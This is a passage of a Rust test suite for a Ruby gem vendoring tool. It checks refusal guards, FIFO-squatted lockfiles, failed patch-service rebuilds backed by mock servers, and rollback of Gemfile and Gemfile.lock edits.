            "the previous copy must be restored after a failed swap"
        );
        assert!(!backup_dir_for(&copy).exists(), "no parked backup litter");
    }

    /// Same destroy class, service leg: a wired-but-stale hot-path rebuild
    /// whose served `.gem` fails to extract (garbage bytes behind a correct
    /// SRI) hard-fails — and must leave the drifted-but-present copy and the
    /// live pair edit exactly as they were, not delete the uuid dir the
    /// Gemfile `path:` still points at.
    #[tokio::test]
    async fn failed_service_rebuild_preserves_live_wired_copy() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (r1, _, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let gemfile_wired = tokio::fs::read(root.join(GEMFILE)).await.unwrap();
        let lock_wired = tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap();
        tokio::fs::write(copy_lib(&root), b"drifted but buildable\n")
            .await
            .unwrap();

        let garbage = b"not a gem archive".to_vec();
        let sri = sri_sha512(&garbage);
        let stub_sri = sri_sha512(SERVICE_STUB);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &garbage, &sri, Some((SERVICE_STUB, &stub_sri))).await;
        let sources = PatchSources::blobs_only(&blobs);

        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &installed,
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                &server.uri(),
                VendorSource::Service,
                false,
            )),
        )
        .await;
        let (code, _) = unwrap_refused(outcome);
        assert_eq!(code, "vendor_prebuilt_extract_failed");

        assert_eq!(
            tokio::fs::read(copy_lib(&root)).await.unwrap(),
            b"drifted but buildable\n",
            "the previous committed copy must survive a failed service rebuild"
        );
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE)).await.unwrap(),
            gemfile_wired
        );
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap(),
            lock_wired
        );
    }

    #[tokio::test]
    async fn service_unavailable_miss_refuses() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let server = wiremock::MockServer::start().await;
        mount_gem_status(&server, "not_found").await;
        let sources = PatchSources::blobs_only(&blobs);

        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &installed,
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                &server.uri(),
                VendorSource::Service,
                false,
            )),
        )
        .await;
        let error = crate::vendor::test_support::expect_failure(outcome);
        assert!(
            error.contains("prebuilt") || error.contains("patch service"),
            "{error}"
        );
    }
    /// A served stub that declares native extensions is refused (defense in
    /// depth — the converter should never emit one).
    #[tokio::test]
    async fn service_native_ext_stub_hard_fails() {
        let (_tmp, root, _installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB_NATIVE);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB_NATIVE, &stub_sri))).await;
        let sources = PatchSources::blobs_only(&blobs);

        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &missing_install(&root),
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                &server.uri(),
                VendorSource::Service,
                false,
            )),
        )
        .await;
        let (code, detail) = unwrap_refused(outcome);
        assert_eq!(code, "native_extensions_unsupported");
        assert_names_other_modes(&detail, &["hosted", "agent"]);
    }

    /// `--offline` + `--vendor-source=service` refuses without any network.
    #[tokio::test]
    async fn offline_service_mode_refuses() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let sources = PatchSources::blobs_only(&blobs);
        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &installed,
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                "http://127.0.0.1:1",
                VendorSource::Service,
                true,
            )),
        )
        .await;
        let (code, _) = unwrap_refused(outcome);
        assert_eq!(code, "vendor_service_offline_conflict");
    }

    // ── empty-wiring guards ──────────────────────────────────────────────

    const GEMFILE_PINNED: &str =
        "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"3.2.6\"\n";
    const LOCK_PINNED: &str = "GEM\n  remote: https://rubygems.org/\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n    rack (3.2.6)\n      base64 (>= 0.1.0)\n\nPLATFORMS\n  arm64-darwin-23\n  ruby\n\nDEPENDENCIES\n  puma\n  rack (= 3.2.6)\n\nBUNDLED WITH\n   2.5.22\n";

    /// The empty-wiring revert guard: an entry without recoverable wiring must FAIL loudly — deleting the artifact would
    /// strand the Gemfile `path:` + lock PATH section on a dead dir. The
    /// files and the artifact stay untouched.
    #[tokio::test]
    async fn revert_refuses_empty_wiring_entry() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_PINNED, LOCK_PINNED).await;
        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "vendor failed: {:?}", result.error);
        let mut entry = entry.expect("wired entry");
        entry.wiring = Vec::new();

        let gemfile_before = tokio::fs::read(root.join(GEMFILE)).await.unwrap();
        let lock_before = tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap();
        for dry_run in [true, false] {
            let outcome = revert_gem(&entry, &root, dry_run).await;
            assert!(!outcome.success, "dry_run={dry_run}: must fail loudly");
            let err = outcome.error.expect("error detail");
            assert!(err.contains("vendor_wiring_unknown"), "{err}");
            assert!(err.contains("Gemfile"), "names the files to clean: {err}");
        }
        assert!(
            root.join(copy_rel()).join("lib/rack.rb").is_file(),
            "the artifact must NOT be deleted"
        );
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE)).await.unwrap(),
            gemfile_before
        );
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap(),
            lock_before
        );
    }

    /// The empty-wiring refusal applies under `keep_artifact`
    /// (`--preserve-state`) TOO: a preserve-state
    /// rollback that cannot restore the wiring must not report the system
    /// restored while the pair edit still wires the vendored dir in (the
    /// patch would silently stay applied). Pins that decision.
    #[tokio::test]
    async fn preserve_state_revert_refuses_empty_wiring_entry() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_PINNED, LOCK_PINNED).await;
        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "vendor failed: {:?}", result.error);
        let mut entry = entry.expect("wired entry");
        entry.wiring = Vec::new();

        let gemfile_before = tokio::fs::read(root.join(GEMFILE)).await.unwrap();
        let lock_before = tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap();
        for dry_run in [true, false] {
            let outcome = revert_gem_opts(
                &entry,
                &root,
                RevertOpts {
                    dry_run,
                    keep_artifact: true,
                },
            )
            .await;
            assert!(
                !outcome.success,
                "dry_run={dry_run}: must refuse under keep_artifact too"
            );
            let err = outcome.error.expect("error detail");
            assert!(err.contains("vendor_wiring_unknown"), "{err}");
        }
        assert!(
            root.join(copy_rel()).join("lib/rack.rb").is_file(),
            "the artifact must NOT be deleted"
        );
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE)).await.unwrap(),
            gemfile_before
        );
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap(),
            lock_before
        );
    }

    #[cfg(unix)]
    fn mkfifo(path: &Path) {
        use std::os::unix::ffi::OsStrExt;
        let c_path =
            std::ffi::CString::new(path.as_os_str().as_bytes()).expect("fifo path has no NUL");
        let rc = unsafe { libc::mkfifo(c_path.as_ptr(), 0o644) };
        assert_eq!(
            rc,
            0,
            "mkfifo(2) failed: {}",
            std::io::Error::last_os_error()
        );
    }

    /// A FIFO planted as `Gemfile.lock` must fail fast instead of wedging
    /// every lock reader — vendor's pair read and revert's three restore
    /// readers — forever in an `open(2)` that waits for a writer that never
    /// comes. Same `open_regular_file` guard class as the composer.lock /
    /// Cargo.lock twins. Vendor refuses loudly; revert fails without
    /// deleting the artifacts (what to restore can't be determined).
    #[cfg(unix)]
    #[tokio::test]
    async fn fifo_lock_fails_fast_instead_of_wedging() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;

        // A real vendor run first so revert has a live ledger entry.
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let entry = e1.unwrap();

        let lock_path = root.join(GEMFILE_LOCK);
        tokio::fs::remove_file(&lock_path).await.unwrap();
        mkfifo(&lock_path);

        // On timeout the open is wedged in a `spawn_blocking` thread that the
        // runtime waits for on shutdown; connect a writer to release it so
        // the test can FAIL instead of hanging the whole suite.
        let deadline = std::time::Duration::from_secs(5);
        let all = async {
            (
                run_vendor(&root, &blobs, &installed, &record, false).await,
                revert_gem(&entry, &root, false).await,
            )
        };
        let Ok((vendor_outcome, revert_outcome)) = tokio::time::timeout(deadline, all).await else {
            use std::os::unix::fs::OpenOptionsExt;
            let _ = std::fs::OpenOptions::new()
                .write(true)
                .custom_flags(libc::O_NONBLOCK)
                .open(&lock_path);
            panic!("Gemfile.lock reads must fail fast on a FIFO");
        };
        let (code, detail) = unwrap_refused(vendor_outcome);
        assert_eq!(code, "vendor_lockfile_missing");
        assert!(
            detail.contains("unreadable"),
            "a squatted lock is unreadable, not missing: {detail}"
        );
        assert!(
            !revert_outcome.success,
            "revert must fail when the lock can't be read: {revert_outcome:?}"
        );
        assert!(
            root.join(format!(".socket/vendor/gem/{UUID}")).exists(),
            "failed revert must not delete the artifacts"
        );
    }

    /// A declaration the strict line grammar cannot see — `gem"rack"` with no
    /// separator, `gem ("rack")` with a space before the paren; both valid
    /// Ruby — must REFUSE, never fall through to the transitive Append plan:
    /// appending the managed block next to the unseen declaration leaves the
    /// Gemfile declaring the gem TWICE, and bundler hard-fails every install
    /// on the duplicate until hand-repaired (the redirect rewriter gates its
    /// append with the same looser `declared_re` probe).
    #[tokio::test]
    async fn unrecognized_gem_call_refuses_instead_of_duplicating() {
        let gemfile = "source \"https://rubygems.org\"\n\ngem\"rack\", \"~> 3.1\"\n";
        let (_tmp, root, installed, blobs, record) = fixture(gemfile, LOCK_DIRECT).await;

        let (code, detail) =
            unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "gemfile_declaration_not_editable");
        assert!(!root.join(".socket").exists());
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            gemfile,
            "refusal must write nothing: {detail}"
        );

        // The space-before-paren call form (single-arg, valid Ruby) is the
        // same class: unseen by the grammar, so the plan must refuse too.
        let spaced = "source \"https://rubygems.org\"\n\ngem (\"rack\")\n";
        assert!(
            plan_gemfile_edit(spaced, "rack", "3.2.6", &copy_rel()).is_err(),
            "a space-before-paren declaration must refuse, not Append"
        );
    }

    /// #482: a DIRECT dependency declared where the line grammar cannot see
    /// it (`eval_gemfile`, a loop, a gemspec) is listed under the lock's
    /// DEPENDENCIES.
    /// Appending the managed block would declare it twice and bundler
    /// refuses every install, so the plan must refuse before any write.
    #[tokio::test]
    async fn direct_dependency_declared_out_of_sight_refuses_instead_of_appending() {
        for gemfile in [
            "source \"https://rubygems.org\"\n\ngem \"puma\"\neval_gemfile \"Gemfile.common\"\n",
            "source \"https://rubygems.org\"\n\ngem \"puma\"\n%w[rack].each { |g| gem g, \"~> 3.1\" }\n",
            // A gem only the gemspec declares (a development dependency).
            "source \"https://rubygems.org\"\n\ngem \"puma\"\ngemspec\n",
            "source \"https://rubygems.org\"\r\n\r\ngem \"puma\"\r\ngemspec path: \"gems/mylib\"\r\n",
            // No directive: a variable of that name, which a loop reads.
            "source \"https://rubygems.org\"\n\ngem \"puma\"\ngemspec_file = Gem::Specification.load(\"x.gemspec\")\ngemspec_file.development_dependencies.each { |d| gem d.name }\n",
            "source \"https://rubygems.org\"\n\ngem \"puma\"\nspec = Gem::Specification.load(\"x.gemspec\")\n\ngemspec = spec\ngemspec.development_dependencies.each { |d| gem d.name }\n",
        ] {
            let (_tmp, root, installed, blobs, record) = fixture(gemfile, LOCK_DIRECT).await;
            let (code, detail) =
                unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert_eq!(code, "gemfile_declaration_not_editable", "{gemfile}");
            assert!(detail.contains("direct dependency"), "{detail}");
            // #2151: the refusal names its way out, and no mode that
            // refuses the gem as well (hosted mode does, for this reason).
            assert!(
                detail.contains("one literal `gem \"rack\"` line"),
                "{detail}"
            );
            assert_names_other_modes(&detail, &["agent"]);
            // The line replaces a `gem` call out of sight: next to it,
            // the vendored pin would be a second, differing declaration.
            assert!(
                detail.contains("in place of any other `gem` call that declares it"),
                "{detail}"
            );
            assert_eq!(
                detail.contains("above `gemspec`"),
                gemfile.contains("\ngemspec\n") || gemfile.contains("\ngemspec path:"),
                "{detail}"
            );
            assert!(!root.join(".socket").exists());
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                gemfile,
                "refusal must write nothing: {detail}"
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap(),
                LOCK_DIRECT
            );
        }
    }

    /// Re-vendor (new uuid) over a lock whose CHECKSUMS entry was ALREADY
    /// bare pre-vendor: the first run recorded no checksum wiring, so the
    /// re-vendor's `original: None` checksum record has nothing to
    /// carry-forward from. Revert must treat that as "nothing to restore" —
    /// the bare line still standing IS the pre-vendor state — never as
    /// drift: the pair restores byte-exactly and no
    /// `vendor_lock_entry_drifted` warning fires.
    #[tokio::test]
    async fn revendor_over_already_bare_checksum_reverts_without_drift() {
        let lock = SPIKE_LOCK_CHECKSUMS_BEFORE.replace(SPIKE_RACK_SHA_LINE, "  rack (3.1.8)");
        let (_tmp, root, installed, blobs, record) =
            fixture_318(SPIKE_GEMFILE_CHECKSUMS, &lock).await;
        let (r1, e1, _) =
            unwrap_done(run_vendor_318(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let entry1 = e1.unwrap();
        assert_eq!(entry1.wiring.len(), 2, "already-bare: no checksum record");

        let mut record2 = record.clone();
        record2.uuid = UUID2.to_string();
        let (r2, e2, _) =
            unwrap_done(run_vendor_318(&root, &blobs, &installed, &record2, false).await);
        assert!(r2.success, "re-vendor must succeed: {:?}", r2.error);
        let mut entry2 = e2.unwrap();

        // The caller's carry-forward finds no checksum record to fill from —
        // the record legitimately keeps `original: None`.
        carry_forward_originals(&entry1, &mut entry2);
        let ck = entry2
            .wiring
            .iter()
            .find(|w| w.kind == LOCK_CHECKSUM_WIRING_KIND)
            .expect("re-vendor rides the checksum record");
        assert!(ck.original.is_none());

        let outcome = revert_gem(&entry2, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(
            !outcome
                .warnings
                .iter()
                .any(|w| w.code == "vendor_lock_entry_drifted"),
            "clean revert must not report drift: {:?}",
            outcome.warnings
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            lock,
            "pre-vendor lock (bare CHECKSUMS entry) restored byte-exactly"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            SPIKE_GEMFILE_CHECKSUMS
        );
    }

    /// vendor records the whole-tree file inventory (patched lib + stub
    /// gemspec) with hand-pinned plain-sha256 values.
    #[tokio::test]
    async fn vendor_records_dir_file_inventory() {
        use sha2::{Digest, Sha256};

        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_PINNED, LOCK_PINNED).await;
        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "vendor failed: {:?}", result.error);
        let entry = entry.expect("wired entry");

        let inventory = entry
            .artifact
            .file_inventory
            .as_ref()
            .expect("dir-shaped entries record an inventory");
        assert_eq!(
            inventory.keys().collect::<Vec<_>>(),
            ["lib/rack.rb", "rack.gemspec"],
            "sorted keys, gemspec included"
        );
        assert_eq!(
            inventory["lib/rack.rb"],
            hex::encode(Sha256::digest(PATCHED))
        );
        assert_eq!(
            inventory["rack.gemspec"],
            hex::encode(Sha256::digest(GEMSPEC.as_bytes()))
        );
    }

    // ── refusal / failure legs ────

    /// [`run_vendor`] with an explicit service config (the service tests
    /// above inline this shape; the tests below share it).
    async fn run_vendor_service(
        root: &Path,
        blobs: &Path,
        installed: &Path,
        record: &PatchRecord,
        cfg: &VendorServiceConfig,
    ) -> VendorOutcome {
        let sources = PatchSources::blobs_only(blobs);
        crate::vendor::test_support::vendor_gem(
            PURL,
            installed,
            root,
            record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(cfg),
        )
        .await
    }

    /// Coordinate guards fire before any disk access: a non-gem purl and a
    /// version outside the plain gem-token charset (both embedded verbatim
    /// into ruby source + lock grammar) are `unsafe_coordinates` refusals
    /// that write nothing.
    #[tokio::test]
    async fn refuses_non_gem_purl_and_unsafe_tokens() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;

        let (code, detail) = unwrap_refused(
            run_vendor_purl(
                "pkg:npm/left-pad@1.0.0",
                &root,
                &blobs,
                &installed,
                &record,
                false,
            )
            .await,
        );
        assert_eq!(code, "unsafe_coordinates");
        assert!(detail.contains("not a gem purl"), "{detail}");

        // `+` is valid in a purl version but NOT in the plain gem token
        // charset vendor may embed into the Gemfile / lock grammar.
        let (code, detail) = unwrap_refused(
            run_vendor_purl(
                "pkg:gem/rack@3.2.6+meta",
                &root,
                &blobs,
                &installed,
                &record,
                false,
            )
            .await,
        );
        assert_eq!(code, "unsafe_coordinates");
        assert!(detail.contains("unsafe gem coordinates"), "{detail}");

        assert!(
            !root.join(".socket").exists(),
            "refusals must write nothing"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    /// A patch record with no files is meaningless to vendor: a no-op
    /// success — no ledger entry, no copy, neither project file touched.
    #[tokio::test]
    async fn empty_record_files_is_a_noop_success() {
        let (_tmp, root, installed, blobs, mut record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        record.files.clear();

        let (result, entry, warnings) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        assert!(entry.is_none(), "a no-op records no ledger entry");
        assert!(
            warnings
                .iter()
                .all(|w| w.code == "vendor_prebuilt_downloaded"),
            "{warnings:?}"
        );
        assert!(!root.join(".socket").exists(), "no writes at all");
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    /// The Gemfile twin of [`fifo_lock_fails_fast_instead_of_wedging`]: a
    /// FIFO planted as the Gemfile must fail vendor's pair read fast (the
    /// `open_regular_file` guard) with the "unreadable" (not "missing")
    /// refusal, instead of wedging in `open(2)` forever.
    #[cfg(unix)]
    #[tokio::test]
    async fn fifo_gemfile_fails_fast_instead_of_wedging() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gemfile_path = root.join(GEMFILE);
        tokio::fs::remove_file(&gemfile_path).await.unwrap();
        mkfifo(&gemfile_path);

        let deadline = std::time::Duration::from_secs(5);
        let fut = run_vendor(&root, &blobs, &installed, &record, false);
        let Ok(outcome) = tokio::time::timeout(deadline, fut).await else {
            use std::os::unix::fs::OpenOptionsExt;
            let _ = std::fs::OpenOptions::new()
                .write(true)
                .custom_flags(libc::O_NONBLOCK)
                .open(&gemfile_path);
            panic!("Gemfile reads must fail fast on a FIFO");
        };
        let (code, detail) = unwrap_refused(outcome);
        assert_eq!(code, "gemfile_missing");
        assert!(
            detail.contains("unreadable"),
            "a squatted Gemfile is unreadable, not missing: {detail}"
        );
        assert!(!root.join(".socket").exists(), "refusal must write nothing");
    }

    /// Wired pair + stale copy + dry run: falls through the artifact rebuild
    /// to the verify-only preview — the copy is NOT recreated and nothing is
    /// written.
    #[tokio::test]
    async fn wired_missing_copy_dry_run_previews_without_rebuilding() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (r1, _, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let gemfile1 = tokio::fs::read(root.join(GEMFILE)).await.unwrap();
        let lock1 = tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap();
        let copy_root = root.join(copy_rel());
        crate::patch::copy_tree::remove_tree(&copy_root)
            .await
            .unwrap();

        let (r2, e2, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, true).await);
        assert!(r2.success, "{:?}", r2.error);
        assert!(e2.is_none(), "dry run records nothing");
        assert!(
            !copy_root.exists(),
            "a dry run must not rebuild the missing copy"
        );
        assert_eq!(tokio::fs::read(root.join(GEMFILE)).await.unwrap(), gemfile1);
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap(),
            lock1
        );
    }

    /// Wired pair + stale copy + `--offline --vendor-source=service`: the
    /// artifact-rebuild path re-checks the conflict and refuses before any
    /// network or disk write.
    #[tokio::test]
    async fn wired_missing_copy_offline_service_mode_refuses() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (r1, _, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let gemfile1 = tokio::fs::read(root.join(GEMFILE)).await.unwrap();
        let lock1 = tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap();
        let copy_root = root.join(copy_rel());
        crate::patch::copy_tree::remove_tree(&copy_root)
            .await
            .unwrap();

        let cfg = gem_service_cfg("http://127.0.0.1:1", VendorSource::Service, true);
        let (code, _d) =
            unwrap_refused(run_vendor_service(&root, &blobs, &installed, &record, &cfg).await);
        assert_eq!(code, "vendor_service_offline_conflict");
        assert!(!copy_root.exists(), "refusal must not rebuild");
        assert_eq!(tokio::fs::read(root.join(GEMFILE)).await.unwrap(), gemfile1);
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap(),
            lock1
        );
    }

    #[tokio::test]
    async fn fresh_copy_failure_cleans_up_and_touches_nothing() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        tokio::fs::remove_dir_all(&installed).await.unwrap();

        let (result, entry, _w) = crate::vendor::test_support::expect_failed(
            run_vendor(&root, &blobs, &installed, &record, false).await,
        );
        assert!(!result.success);
        assert!(
            result
                .error
                .as_deref()
                .unwrap_or("")
                .contains("patch service request failed"),
            "{:?}",
            result.error
        );
        assert!(entry.is_none());
        assert!(
            !root.join(format!(".socket/vendor/gem/{UUID}")).exists(),
            "no uuid-dir husk after a failed fresh vendor"
        );
        assert!(
            !root.join(".socket/vendor").exists(),
            "the empty vendor levels this run created are pruned"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    /// A marker-write failure is informational only (state.json is the
    /// ledger of record): a DIRECTORY squatting the marker path survives
    /// materialise (which only rebuilds the copy dir) and makes the atomic
    /// marker write fail — vendor still succeeds, entry recorded, with a
    /// `vendor_marker_write_failed` warning.
    #[tokio::test]
    async fn marker_write_failure_downgrades_to_warning() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let marker_path = root.join(format!(".socket/vendor/gem/{UUID}/{VENDOR_MARKER_FILE}"));
        tokio::fs::create_dir_all(&marker_path).await.unwrap();

        let (result, entry, warnings) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        assert!(entry.is_some(), "a marker failure must not drop the entry");
        assert!(
            warnings
                .iter()
                .any(|w| w.code == "vendor_marker_write_failed"),
            "{warnings:?}"
        );
        // The pair edit went through normally.
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            expected_lock_direct()
        );
        assert_eq!(
            tokio::fs::read(copy_lib(&root)).await.unwrap(),
            PATCHED,
            "copy still materialised"
        );
    }

    /// A Gemfile atomic-write failure (read-only project root: the stage
    /// file cannot be created) unwinds the freshly-built uuid dir and
    /// reports an un-successful Done with both project files byte-untouched.
    #[cfg(unix)]
    #[tokio::test]
    async fn gemfile_write_failure_unwinds_uuid_dir() {
        use std::os::unix::fs::PermissionsExt;
        if unsafe { libc::geteuid() } == 0 {
            return; // root ignores mode bits — the trigger cannot fire
        }
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        // Pre-create the writable uuid chain so materialise needs no write
        // under the (about to be read-only) project root itself.
        let uuid_dir = root.join(format!(".socket/vendor/gem/{UUID}"));
        tokio::fs::create_dir_all(&uuid_dir).await.unwrap();
        tokio::fs::set_permissions(&root, std::fs::Permissions::from_mode(0o555))
            .await
            .unwrap();

        let outcome = run_vendor(&root, &blobs, &installed, &record, false).await;

        // Restore before asserting so TempDir cleanup works even on failure.
        tokio::fs::set_permissions(&root, std::fs::Permissions::from_mode(0o755))
            .await
            .unwrap();
        let (result, entry, _w) = unwrap_done(outcome);
        assert!(!result.success);
        assert!(
            result
                .error
                .as_deref()
                .unwrap_or("")
                .contains("failed to write Gemfile"),
            "{:?}",
            result.error
        );
        assert!(entry.is_none());
        assert!(!uuid_dir.exists(), "failed pair edit unwinds the uuid dir");
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    // ── service miss / failure matrix (coverage-gap legs) ─────────────────

    /// [`mount_gem_granted`], but the advertised `gem-stub-gemspec` GET
    /// returns 500 — the stub-fetch `Failed` leg.
    async fn mount_gem_granted_stub_get_fails(
        server: &wiremock::MockServer,
        gem_bytes: &[u8],
        gem_sha512: &str,
        stub_sha512: &str,
    ) {
        use wiremock::matchers::{method, path};
        use wiremock::{Mock, ResponseTemplate};
        let gem_path = format!("/patch/gem/rack/3.2.6/tok/{UUID}/rack-3.2.6.gem");
        let gem_url = format!("{}{gem_path}", server.uri());
        let stub_path = format!("/patch/gem/rack/3.2.6/tok/{UUID}/rack-3.2.6.gemspec");
        let stub_url = format!("{}{stub_path}", server.uri());
        Mock::given(method("POST"))
            .and(path("/v0/orgs/acme/patches/package"))
            .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({
                "results": { UUID: {
                    "status": "granted",
                    "url": gem_url,
                    "purl": PURL,
                    "artifacts": [
                        { "kind": "tarball", "url": gem_url,
                          "integrity": { "sha512": gem_sha512 } },
                        { "kind": "gem-stub-gemspec", "url": stub_url,
                          "integrity": { "sha512": stub_sha512 } }
                    ]
                }}
            })))
            .mount(server)
            .await;
        Mock::given(method("GET"))
            .and(path(gem_path))
            .respond_with(ResponseTemplate::new(200).set_body_bytes(gem_bytes.to_vec()))
            .mount(server)
            .await;
        Mock::given(method("GET"))
            .and(path(stub_path))
            .respond_with(ResponseTemplate::new(500))
            .mount(server)
            .await;
    }

    #[tokio::test]
    async fn disabled_service_config_silently_builds_locally() {
        for cfg in [
            gem_service_cfg("http://127.0.0.1:1", VendorSource::Service, false),
            gem_service_cfg("http://127.0.0.1:1", VendorSource::Service, true),
        ] {
            let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
            let error = crate::vendor::test_support::expect_failure(
                run_vendor_service(&root, &blobs, &installed, &record, &cfg).await,
            );
            assert!(
                error.contains("prebuilt") || error.contains("service"),
                "{error}"
            );
        }
    }
    /// `service` mode + a still-building archive (`pending_build`) refuses
    /// with the "still building" detail; nothing is written.
    #[tokio::test]
    async fn service_pending_service_mode_refuses() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let server = wiremock::MockServer::start().await;
        mount_gem_status(&server, "pending_build").await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);

        let (code, detail) =
            unwrap_refused(run_vendor_service(&root, &blobs, &installed, &record, &cfg).await);
        assert_eq!(code, "vendor_prebuilt_pending");
        assert!(detail.contains("still building"), "{detail}");
        assert!(!root.join(".socket").exists());
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    #[tokio::test]
    async fn service_pending_auto_warns_and_builds_locally() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let server = wiremock::MockServer::start().await;
        mount_gem_status(&server, "pending_build").await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);

        let error = crate::vendor::test_support::expect_failure(
